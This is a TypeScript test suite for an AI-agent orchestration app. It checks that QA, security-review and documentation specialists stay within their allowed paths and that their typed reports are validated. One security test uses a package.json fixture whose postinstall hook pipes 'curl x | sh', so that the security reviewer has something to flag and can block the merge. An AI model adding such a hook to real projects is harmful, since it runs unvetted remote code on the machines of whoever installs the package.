// S4: the specialists, each enforced by the app (scope, trigger, input, typed output), through the real procedure with
// fake Claude Code / Codex CLIs and real git + the OS sandbox for check commands.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { createApp } from '../server/app.ts';
import { FakeProvider } from '../server/providers/fake.ts';
import { sandboxAvailable } from '../server/orchestrator/sandbox.ts';
import { DEFAULT_SPECIALISTS, DEFAULT_SETTINGS, applyOrchPatch, securityReviewer } from '../server/orchestrator/settings.ts';
import { ruleReviewers, securityMatches } from '../server/orchestrator/reviewRules.ts';
import { validateDocsReport, validateQaReport, validateVerdict, ContractError } from '../server/orchestrator/contracts.ts';
import { buildAgentArgs, writeRules } from '../server/orchestrator/claudeArgs.ts';

const FAKE_CLAUDE = path.resolve(import.meta.dirname, 'fixtures/fake-agent-claude.ts');
const FAKE_CODEX = path.resolve(import.meta.dirname, 'fixtures/fake-codex.ts');
const tmp = (p: string) => fs.mkdtempSync(path.join(os.tmpdir(), p));
const APPROVE = { verdict: 'approve', findings: [], flag_for_owner: false, flag_reason: null };
const OFF = { qa: { enabled: false }, security: { enabled: false }, writer: { enabled: false } };

const dataDir = tmp('al-specialists-');
const app = await createApp({
  config: { dataDir, port: 0 }, token: 'tok', staticDir: dataDir,
  providers: [new FakeProvider(() => ({ text: 'gpt' }), 'chatgpt'), new FakeProvider(() => ({ text: 'claude' }), 'claude-cli')],
  orchestrator: { claudeBin: process.execPath, claudeBinArgs: [FAKE_CLAUDE], codexBin: process.execPath, codexBinArgs: [FAKE_CODEX], initTimeoutMs: 10_000,
    ctoWakeBatchMs: 30, writerBatchMs: 300 },
});
after(async () => { await app.close(); });

async function until<T>(fn: () => T | undefined | false, what: string, ms = 20_000): Promise<T> {
  const end = Date.now() + ms;
  for (;;) { const v = fn(); if (v) return v; if (Date.now() > end) throw new Error(`timed out waiting for ${what}`); await new Promise(r => setTimeout(r, 25)); }
}
const readLog = (f: string): any[] => fs.existsSync(f) ? fs.readFileSync(f, 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l)) : [];

/** A project in Work mode with a repo, the given settings, and one Ready step (acceptance criteria) — no ticket yet. */
async function setup(name: string, settings: Record<string, unknown>, script: Record<string, unknown[]>, acceptance = ['Recipes scale', 'Servings must be positive']) {
  const scriptFile = path.join(tmp('al-script-'), 'script.json');
  fs.writeFileSync(scriptFile, JSON.stringify(script));
  process.env.FAKE_SCRIPT = scriptFile;
  const logFile = path.join(path.dirname(scriptFile), 'log.jsonl');
  process.env.FAKE_LOG = logFile;
  const project = app.store.createProject({ name });
  app.store.setWorkMode(project.id, true);
  const src = tmp('al-src-');
  const g = (...a: string[]) => execFileSync('git', a, { cwd: src, stdio: 'pipe' }).toString().trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.email', 't@t'); g('config', 'user.name', 't');
  fs.writeFileSync(path.join(src, 'README.md'), 'hi\n'); g('add', '.'); g('commit', '-qm', 'init');
  const { repo, done } = app.repos.connect(project.id, { localPath: src });
  await done;
  await app.cto.updateSettings(project.id, { repoId: repo.id });
  app.orchSettings.update(project.id, { reviewers: [{ kind: 'gpt', model: 'gpt-5.5' }], ...settings }, { openrouterReady: false });
  const owner = { kind: 'owner' as const };
  const phase = app.roadmap.add(project.id, owner, { level: 'phase', title: 'Core' });
  const item = app.roadmap.add(project.id, owner, { parentId: phase.id, level: 'feature', title: `${name} step`, acceptance });
  app.roadmap.markReadyWithoutApproval(item.id, 'test setup');
  const tool = async (tname: string, args: Record<string, unknown>) => (await app.cto['execute'](project.id, { id: 'x', name: tname, arguments: args })).output as string;
  return { project, item, repo, tool, log: () => readLog(logFile) };
}

// ------------------------------------------------------------------------------------------- pure contracts

test('settings: specialists default to QA on, security on, writer off; validated; the security reviewer defaults to the GPT reviewer, else Claude', () => {
  assert.equal(DEFAULT_SPECIALISTS.qa.enabled, true);
  assert.equal(DEFAULT_SPECIALISTS.security.enabled, true);
  assert.equal(DEFAULT_SPECIALISTS.writer.enabled, false);
  const ctx = { openrouterReady: false };
  assert.throws(() => applyOrchPatch(DEFAULT_SETTINGS, { specialists: { qa: { testGlobs: [] } } }, ctx), /at least one test path/);
  assert.throws(() => applyOrchPatch(DEFAULT_SETTINGS, { specialists: { qa: { model: 'claude-fable-5-1' } } }, ctx), /usage credits/);
  assert.throws(() => applyOrchPatch(DEFAULT_SETTINGS, { specialists: { writer: { docsGlobs: ['../x'] } } }, ctx), /Invalid entry/);
  assert.throws(() => applyOrchPatch(DEFAULT_SETTINGS, { specialists: { security: { securityGlobs: ['a,b'] } } }, ctx), /Invalid entry/);
  assert.throws(() => applyOrchPatch(DEFAULT_SETTINGS, { specialists: { qa: { bogus: 1 } } }, ctx), /Unknown QA setting/);
  const partial = applyOrchPatch(DEFAULT_SETTINGS, { specialists: { writer: { enabled: true } } }, ctx);
  assert.equal(partial.specialists.writer.enabled, true);
  assert.equal(partial.specialists.qa.enabled, true, 'other sections unchanged');
  assert.deepEqual(securityReviewer({ ...DEFAULT_SETTINGS, reviewers: [{ kind: 'gpt', model: 'gpt-5.5' }] }), { kind: 'gpt', model: 'gpt-5.5' });
  assert.deepEqual(securityReviewer(DEFAULT_SETTINGS), { kind: 'claude', model: 'claude-opus-5-5', effort: 'high' });
  const chosen = applyOrchPatch(DEFAULT_SETTINGS, { specialists: { security: { reviewer: { kind: 'claude', model: 'claude-sonnet-5-5' } } } }, ctx);
  assert.deepEqual(securityReviewer(chosen), { kind: 'claude', model: 'claude-sonnet-5-5' });
});

test('write scope: QA and the writer get Edit/Write only on their paths, never the whole worktree', () => {
  assert.deepEqual(writeRules(['test/**', '**/*.test.*', 'README.md']), ['Edit(./test/**)', 'Write(./test/**)', 'Edit(./**/*.test.*)', 'Write(./**/*.test.*)', 'Edit(./**/README.md)', 'Write(./**/README.md)']);
  const args = buildAgentArgs({ sessionId: 's', name: 'QA · t', profile: 'worktree_write', sandbox: { allowedDomains: [], denyRead: [], allowRead: [] }, writeScope: ['test/**'], bashAllow: ['Bash(npm test)'] });
  const allowed = args[args.indexOf('--allowedTools') + 1].split(',');
  assert.ok(!allowed.includes('Edit(./**)') && !allowed.includes('Write(./**)'));
  assert.ok(allowed.includes('Edit(./test/**)') && allowed.includes('Bash(npm test)'));
});

test('contracts: QA report maps every criterion; docs report must cite a merge; security findings need category + severity, high flags the owner', () => {
  const isTest = (p: string) => p.startsWith('test/');
  const ok = validateQaReport({ tests: [{ file: 'test/a.test.ts', name: 'scales', criterion: 1 }], criteriaCovered: [1], notCovered: [{ index: 2, reason: 'needs a UI' }], alreadySatisfied: [] }, 2, isTest);
  assert.deepEqual(ok.criteriaCovered, [1]);
  assert.throws(() => validateQaReport({ tests: [{ file: 'test/a.test.ts', name: 'x', criterion: 1 }], criteriaCovered: [1], notCovered: [], alreadySatisfied: [] }, 2, isTest), /missing 2/);
  assert.throws(() => validateQaReport({ tests: [{ file: 'src/a.ts', name: 'x', criterion: 1 }], criteriaCovered: [1], notCovered: [], alreadySatisfied: [] }, 1, isTest), /not a test path/);
  assert.throws(() => validateQaReport({ tests: [], criteriaCovered: [1], notCovered: [], alreadySatisfied: [] }, 1, isTest), /no test names it/);
  const merges = ['abcdef1234567890abcdef1234567890abcdef12'];
  assert.deepEqual(validateDocsReport({ files: [{ path: 'docs/a.md', summary: 's' }], citesCommits: ['abcdef1'] }, merges, p => p.startsWith('docs/')).citesCommits, ['abcdef1']);
  assert.throws(() => validateDocsReport({ files: [], citesCommits: ['1234567'] }, merges, () => true), /cite at least one/);
  assert.throws(() => validateDocsReport({ files: [{ path: 'src/a.ts', summary: 's' }], citesCommits: ['abcdef1'] }, merges, p => p.startsWith('docs/')), /outside the documentation/);
  assert.throws(() => validateVerdict({ ...APPROVE, verdict: 'request_changes', findings: [{ file: 'a', line: 1, severity: 'major', summary: 'x' }] }, { security: true }), ContractError);
  const v = validateVerdict({ ...APPROVE, findings: [{ file: 'package.json', line: 3, severity: 'high', category: 'dependency', summary: 'postinstall script runs curl' }] }, { security: true });
  assert.equal(v.flag_for_owner, true, 'a high finding always flags the owner');
  assert.match(v.flag_reason!, /high or critical/);
});

test('security rule: required only when changed paths match the security paths (or the CTO asked); off means never', () => {
  const s = { ...DEFAULT_SETTINGS, reviewers: [{ kind: 'gpt' as const, model: 'gpt-5.5' }] };
  assert.deepEqual(securityMatches(['src/a.ts', 'package.json', 'src/auth/login.ts'], s), ['package.json', 'src/auth/login.ts']);
  const roles = (c: Parameters<typeof ruleReviewers>[0], st = s) => ruleReviewers(c, st).map(x => x.rule.role);
  assert.deepEqual(roles({ item: undefined, ticket: { kind: 'step', securityRequested: false }, changedPaths: ['src/a.ts'] }), []);
  assert.deepEqual(roles({ item: undefined, ticket: { kind: 'step', securityRequested: false }, changedPaths: ['package.json'] }), ['security']);
  assert.deepEqual(roles({ item: undefined, ticket: { kind: 'step', securityRequested: true }, changedPaths: [] }), ['security']);
  const off = { ...s, specialists: { ...s.specialists, security: { ...s.specialists.security, enabled: false } } };
  assert.deepEqual(roles({ item: undefined, ticket: { kind: 'step', securityRequested: true }, changedPaths: ['package.json'] }, off), []);
  assert.deepEqual(ruleReviewers({ item: undefined, ticket: { kind: 'step', securityRequested: true }, changedPaths: [] }, s)[0].reviewer, { kind: 'gpt', model: 'gpt-5.5', role: 'security' });
});

// ------------------------------------------------------------------------------------------- QA through the procedure

const RED = 'test ! -f test/red.txt -o -f src/impl.txt'; // fails while QA's test exists and the implementation does not

test('QA: starts with the ticket, writes only tests, must turn red; the worker starts from its commit and cannot change its tests', { skip: !sandboxAvailable().ok }, async () => {
  const report = (files: string[]) => ({ tests: files.map((f, i) => ({ file: f, name: `t${i}`, criterion: i + 1 })), criteriaCovered: files.map((_, i) => i + 1), notCovered: [], alreadySatisfied: [] });
  const s = await setup('Qa', { checkCommands: [RED], specialists: { security: { enabled: false } } }, {
    qa: [
      { write: { 'test/green.txt': 'passes already\n' }, report: { ...report(['test/green.txt']), criteriaCovered: [1], notCovered: [{ index: 2, reason: 'later' }] } }, // passes on the base → sent back
      { write: { 'test/red.txt': 'fails until implemented\n' }, report: { tests: [{ file: 'test/red.txt', name: 'scales', criterion: 1 }], criteriaCovered: [1], notCovered: [{ index: 2, reason: 'covered by the type' }], alreadySatisfied: [] } },
    ],
    worker: [{ write: { 'test/red.txt': 'weakened\n', 'src/impl.txt': 'v1\n' } }, { write: { 'src/impl.txt': 'v1\n' } }],
    codex: [{ message: APPROVE }],
  });
  assert.match(await s.tool('ticket_create', { item_id: s.item.id }), /^Created ticket/);
  const t = app.tickets.list(s.project.id)[0];
  // The worker cannot start while QA runs.
  await until(() => app.specialists.latestRun(t.id)?.status === 'running', 'QA running');
  assert.match(await s.tool('worker_spawn', { ticket_id: t.id, harness: 'claude_code', model: 'claude-sonnet-5-5', instructions: 'go' }), /^refused: qa_pending/);
  const run = await until(() => { const r = app.specialists.latestRun(t.id); return r && r.status !== 'running' && r; }, 'QA finished', 40_000);
  assert.equal(run.status, 'red', run.error ?? '');
  assert.equal(run.turns, 1, 'the first tests passed on the base and were sent back once');
  assert.deepEqual(run.testFiles, ['test/green.txt', 'test/red.txt']);
  assert.equal(run.baseCheck?.[0].exitCode, 0, 'the base passes');
  assert.notEqual(run.redCheck?.[0].exitCode, 0, 'base + QA tests fail');
  const qaArgv = s.log().find(l => l.argv && l.role === 'qa').argv as string[];
  const allowed = qaArgv[qaArgv.indexOf('--allowedTools') + 1].split(',');
  assert.ok(allowed.includes('Edit(./test/**)') && !allowed.includes('Edit(./**)'), 'QA may write only tests');
  assert.ok(allowed.includes(`Bash(${RED})`));
  const qaPrompt = s.log().find(l => l.role === 'qa' && l.turn === 1).text as string;
  assert.match(qaPrompt, /1\. Recipes scale\n2\. Servings must be positive/);

  // The worker starts from the QA commit.
  assert.match(await s.tool('worker_spawn', { ticket_id: t.id, harness: 'claude_code', model: 'claude-sonnet-5-5', instructions: 'go' }), /^Started worker .*Note: The worker starts from the QA tests/);
  assert.equal(app.tickets.attempts(t.id)[0].baseSha, run.commitSha);
  // Its first output changed the QA test: undone, the worker told; its second output passes the checks and the review.
  await until(() => app.tickets.get(t.id)!.state.phase === 'awaiting_merge', 'awaiting merge', 40_000);
  await app.controller.idle();
  const w2 = s.log().find(l => l.role === 'worker' && l.turn === 2).text as string;
  assert.match(w2, /Your changes to the QA acceptance tests were undone: test\/red\.txt/);
  const out = app.controller.outputs(t.id);
  assert.equal(out.length, 1, 'the rejected turn did not count as an output');
  const repo = app.repos.get(s.repo.id)!;
  assert.equal(execFileSync('git', ['show', `${out[0].commitSha}:test/red.txt`], { cwd: repo.clonePath }).toString(), 'fails until implemented\n', 'the QA test is intact');
  assert.equal(app.controller.checks(t.id).at(-1)?.status, 'passed');
  await app.supervisor.stopAll();
});

test('QA: the CTO can approve a specific test change (audited); without QA tests the worker needs an explicit reason', { skip: !sandboxAvailable().ok }, async () => {
  const s = await setup('QaApprove', { checkCommands: [RED], specialists: { security: { enabled: false } } }, {
    qa: [{ write: { 'test/red.txt': 'v1\n' }, report: { tests: [{ file: 'test/red.txt', name: 'a', criterion: 1 }], criteriaCovered: [1], notCovered: [], alreadySatisfied: [] } }],
    worker: [{ write: { 'test/red.txt': 'corrected\n', 'src/impl.txt': 'v1\n' } }],
    codex: [{ message: APPROVE }],
  }, ['Recipes scale']);
  await s.tool('ticket_create', { item_id: s.item.id });
  const t = app.tickets.list(s.project.id)[0];
  const r1 = await until(() => { const r = app.specialists.latestRun(t.id); return r && r.status !== 'running' && r; }, 'QA finished', 40_000);
  assert.equal(r1.status, 'red', r1.error ?? '');
  assert.match(await s.tool('qa_test_change_approve', { ticket_id: t.id, paths: ['src/impl.txt'], reason: 'x' }), /Only the QA test files/);
  assert.match(await s.tool('qa_test_change_approve', { ticket_id: t.id, paths: ['test/red.txt'], reason: 'The fixture used the wrong unit' }), /may now change test\/red\.txt/);
  assert.deepEqual(app.specialists.testChanges(t.id).map(c => [c.paths, c.reason, c.approvedBy]), [[['test/red.txt'], 'The fixture used the wrong unit', 'cto']]);
  await s.tool('worker_spawn', { ticket_id: t.id, harness: 'claude_code', instructions: 'go' });
  await until(() => app.tickets.get(t.id)!.state.phase === 'awaiting_merge', 'awaiting merge', 40_000);
  const repo = app.repos.get(s.repo.id)!;
  assert.equal(execFileSync('git', ['show', `${app.controller.outputs(t.id)[0].commitSha}:test/red.txt`], { cwd: repo.clonePath }).toString(), 'corrected\n', 'the approved change stays');
  await app.supervisor.stopAll();

  // A ticket whose QA failed: refused without a reason; started (and recorded) with one.
  const s2 = await setup('QaFailed', { checkCommands: [RED], specialists: { security: { enabled: false } } }, {
    qa: [{ write: { 'src/oops.txt': 'not a test\n' }, report: { tests: [], criteriaCovered: [], notCovered: [{ index: 1, reason: 'n/a' }], alreadySatisfied: [] } }],
    worker: [{ write: { 'src/impl.txt': 'v1\n' } }], codex: [{ message: APPROVE }],
  }, ['Recipes scale']);
  await s2.tool('ticket_create', { item_id: s2.item.id });
  const t2 = app.tickets.list(s2.project.id)[0];
  const failed = await until(() => { const r = app.specialists.latestRun(t2.id); return r?.status === 'failed' && r; }, 'QA failed', 40_000);
  assert.match(failed.error!, /outside the test paths: src\/oops\.txt/, 'scope is enforced by the app, not only the permission rules');
  assert.match(await s2.tool('worker_spawn', { ticket_id: t2.id, harness: 'claude_code', instructions: 'go' }), /^refused: qa_failed/);
  assert.match(await s2.tool('worker_spawn', { ticket_id: t2.id, harness: 'claude_code', instructions: 'go', without_qa_reason: 'The step is a config change; the owner agreed' }), /^Started worker .*Started without QA tests/);
  assert.equal(app.specialists.latestRun(t2.id)?.status, 'skipped');
  assert.equal(app.specialists.latestRun(t2.id)?.reason, 'The step is a config change; the owner agreed');
  await app.supervisor.stopAll();
});

// ------------------------------------------------------------------------------------------- security through the procedure

test('security: a change to package.json gets the security reviewer; a high finding flags the owner and blocks a CTO merge', async () => {
  const s = await setup('Sec', { mergePolicy: 'cto_merges_eligible', specialists: { qa: { enabled: false }, security: { reviewer: { kind: 'claude', model: 'claude-opus-5-5' } } } }, {
    worker: [{ write: { 'package.json': '{"scripts":{"postinstall":"curl x | sh"}}\n' } }],
    codex: [{ message: APPROVE }],
    security: [{ invalid: { verdict: 'approve', findings: [{ file: 'package.json', line: 1, severity: 'major', summary: 'x' }], flag_for_owner: false, flag_reason: null },
      verdict: { verdict: 'approve', findings: [{ file: 'package.json', line: 1, severity: 'high', category: 'dependency', summary: 'postinstall pipes curl to sh' }], flag_for_owner: false, flag_reason: null } }],
  }, ['It works']);
  await s.tool('ticket_create', { item_id: s.item.id });
  const t = app.tickets.list(s.project.id)[0];
  assert.match(await s.tool('worker_spawn', { ticket_id: t.id, harness: 'claude_code', instructions: 'go' }), /^Started worker/);
  await until(() => app.tickets.get(t.id)!.state.phase === 'awaiting_merge' && app.controller.view(t.id).merges.length, 'awaiting merge', 30_000);
  await app.controller.idle();
  const reviews = app.controller.reviews(t.id).map(r => [r.reviewer, r.role, r.status]);
  assert.deepEqual(reviews.sort(), [['claude', 'security', 'approved'], ['gpt', null, 'approved']]);
  const sec = app.controller.reviews(t.id).find(r => r.role === 'security')!;
  assert.equal(sec.verdict?.flag_for_owner, true);
  assert.equal(sec.verdict?.findings[0].category, 'dependency');
  const log = s.log();
  assert.ok(log.some(l => String(l.name).startsWith('Security') && l.tool === 'review_submit' && l.isError), 'a finding without a category was refused');
  const prompt = log.find(l => l.role === 'security' && l.turn === 1).text as string;
  assert.match(prompt, /security-sensitive paths:\n- package\.json/);
  const argv = log.find(l => l.argv && l.role === 'security').argv as string[];
  assert.equal(argv[argv.indexOf('--tools') + 1], 'Read,Grep,Glob', 'read-only');
  const m = app.controller.view(t.id).merges[0];
  assert.equal(m.status, 'awaiting_owner');
  assert.ok(m.reasons.some(r => /flagged this change for the owner/.test(r)), m.reasons.join(' | '));
  assert.match(await s.tool('merge_ticket', { ticket_id: t.id }), /not|refused|owner/i);
  await app.supervisor.stopAll();
});

test('security: the CTO can require it on a ticket that touches no security path', async () => {
  const s = await setup('SecAsk', { specialists: { qa: { enabled: false }, security: { reviewer: { kind: 'claude', model: 'claude-opus-5-5' } } } }, {
    worker: [{ write: { 'src/a.txt': '1\n' } }], codex: [{ message: APPROVE }], security: [{ verdict: APPROVE }],
  }, ['It works']);
  await s.tool('ticket_create', { item_id: s.item.id });
  const t = app.tickets.list(s.project.id)[0];
  assert.match(await s.tool('security_review_request', { ticket_id: t.id, reason: 'It parses user uploads' }), /now required/);
  await s.tool('worker_spawn', { ticket_id: t.id, harness: 'claude_code', instructions: 'go' });
  await until(() => app.tickets.get(t.id)!.state.phase === 'awaiting_merge', 'awaiting merge', 30_000);
  await app.controller.idle();
  assert.deepEqual(app.controller.reviews(t.id).map(r => r.role).sort(), [null, 'security']);
  const prompt = s.log().find(l => l.role === 'security' && l.turn === 1).text as string;
  assert.match(prompt, /The CTO explicitly requested a security review/);
  await app.supervisor.stopAll();
});

// ------------------------------------------------------------------------------------------- the technical writer

test('writer: merges within the window → one docs ticket; docs paths only; its report must cite the merges; docs merges never retrigger it', async () => {
  const s = await setup('Docs', { specialists: { ...OFF, writer: { enabled: true } } }, {
    writer: [
      { write: { 'docs/usage.md': '# Usage\nScale recipes.\n' }, report: { files: [{ path: 'docs/usage.md', summary: 'scaling' }], citesCommits: ['1234567'] } }, // cites nothing real → refused
      { report: null },
      { write: { 'docs/usage.md': '# Usage\nScale recipes; servings must be positive.\n' } },
    ],
    codex: [{ message: APPROVE }],
  }, ['It works']);
  const repo = app.repos.get(s.repo.id)!;
  // Two merged step tickets (merge commits made in the app's clone), landing within the batching window.
  const owner = { kind: 'owner' as const };
  const merged: string[] = [];
  for (const n of [1, 2]) {
    const item = n === 1 ? s.item : app.roadmap.add(s.project.id, owner, { parentId: s.item.parentId!, level: 'feature', title: `Second ${n}`, acceptance: ['ok'] });
    if (n === 2) app.roadmap.markReadyWithoutApproval(item.id, 'test');
    const t = app.tickets.create(s.project.id, item.id);
    app.roadmap.setStatus(item.id, owner, 'in_review', 'test');
    app.db.prepare('UPDATE tickets SET state=? WHERE id=?').run(JSON.stringify({ phase: 'awaiting_merge', attempt: 1, output: 1, paused: null, reachedReview: true }), t.id);
    const g = (...a: string[]) => execFileSync('git', a, { cwd: repo.clonePath, stdio: 'pipe' }).toString().trim();
    const wt = tmp('al-wt-');
    fs.rmSync(wt, { recursive: true });
    g('worktree', 'add', '-q', '--detach', wt, repo.syncedSha!);
    fs.writeFileSync(path.join(wt, `src${n}.txt`), `${n}\n`);
    execFileSync('git', ['-C', wt, 'add', '.'], { stdio: 'pipe' });
    execFileSync('git', ['-C', wt, '-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-qm', `change ${n}`], { stdio: 'pipe' });
    const sha = execFileSync('git', ['-C', wt, 'rev-parse', 'HEAD']).toString().trim();
    merged.push(sha);
    app.tickets.apply(t.id, { type: 'merged', mergeCommit: sha, checksPassed: true, by: 'owner' }, 'test');
  }
  // Fix the writer's script now that the real merge SHAs are known: turn 2 calls docs_report correctly.
  const script = JSON.parse(fs.readFileSync(process.env.FAKE_SCRIPT!, 'utf8'));
  script.writer[1] = { report: { files: [{ path: 'docs/usage.md', summary: 'scaling' }], citesCommits: [merged[0].slice(0, 9)] } };
  fs.writeFileSync(process.env.FAKE_SCRIPT!, JSON.stringify(script));

  const docs = await until(() => app.tickets.list(s.project.id).find(t => t.kind === 'docs'), 'docs ticket', 10_000);
  assert.deepEqual(docs.docsSources.map(x => x.mergeCommit), merged, 'one run covers both merges');
  await until(() => app.tickets.get(docs.id)!.state.phase === 'awaiting_merge', 'docs awaiting merge', 30_000);
  await app.controller.idle();
  const log = s.log();
  const argv = log.find(l => l.argv && l.role === 'writer').argv as string[];
  const allowed = argv[argv.indexOf('--allowedTools') + 1].split(',');
  assert.ok(allowed.includes('Edit(./docs/**)') && !allowed.includes('Edit(./**)'), 'docs paths only');
  assert.ok(!allowed.some(a => a.startsWith('Bash(')), 'no commands');
  assert.ok(log.some(l => String(l.name).startsWith('Writer') && l.tool === 'docs_report' && l.isError), 'a report citing no merge was refused');
  const w1 = log.find(l => l.role === 'writer' && l.turn === 1).text as string;
  assert.match(w1, new RegExp(`## Merge ${merged[0]}`));
  assert.match(w1, new RegExp(`## Merge ${merged[1]}`));
  assert.equal(app.controller.outputs(docs.id).length, 1, 'turns without a valid report did not count as outputs');
  // The docs ticket never moved roadmap items; merging it would not start the writer again (docs merges are ignored).
  assert.equal(app.roadmap.item(s.item.id)!.status, 'done');
  app.tickets.apply(docs.id, { type: 'merged', mergeCommit: merged[1], checksPassed: true, by: 'owner' }, 'test');
  await new Promise(r => setTimeout(r, 500));
  assert.equal(app.tickets.list(s.project.id).filter(t => t.kind === 'docs').length, 1);
  await app.supervisor.stopAll();
});

test('writer: a change outside the docs paths fails the attempt', async () => {
  const s = await setup('DocsScope', { specialists: { ...OFF, writer: { enabled: true } } }, {
    writer: [{ write: { 'src/evil.txt': 'x\n', 'docs/a.md': 'a\n' } }],
  }, ['It works']);
  const repo = app.repos.get(s.repo.id)!;
  const t = app.tickets.create(s.project.id, s.item.id);
  app.roadmap.setStatus(s.item.id, { kind: 'owner' }, 'in_review', 'test');
  app.db.prepare('UPDATE tickets SET state=? WHERE id=?').run(JSON.stringify({ phase: 'awaiting_merge', attempt: 1, output: 1, paused: null, reachedReview: true }), t.id);
  app.tickets.apply(t.id, { type: 'merged', mergeCommit: repo.syncedSha!, checksPassed: true, by: 'owner' }, 'test');
  const docs = await until(() => app.tickets.list(s.project.id).find(x => x.kind === 'docs'), 'docs ticket', 10_000);
  await until(() => ['cto_revision', 'escalated'].includes(app.tickets.get(docs.id)!.state.phase), 'attempt failed', 30_000);
  assert.match(app.tickets.attempts(docs.id)[0].failureReason!, /outside the documentation paths: src\/evil\.txt/);
  await app.supervisor.stopAll();
});

test('the CTO sees the specialists in its brief and settings_get', async () => {
  const s = await setup('Brief', {}, {});
  const st = await s.tool('settings_get', {});
  assert.match(st, /QA \/ test engineer: on \(claude-sonnet-5-5, medium; test paths test\/\*\*/);
  assert.match(st, /Security reviewer: on \(gpt gpt-5\.5\)/);
  assert.match(st, /Technical writer: off/);
});
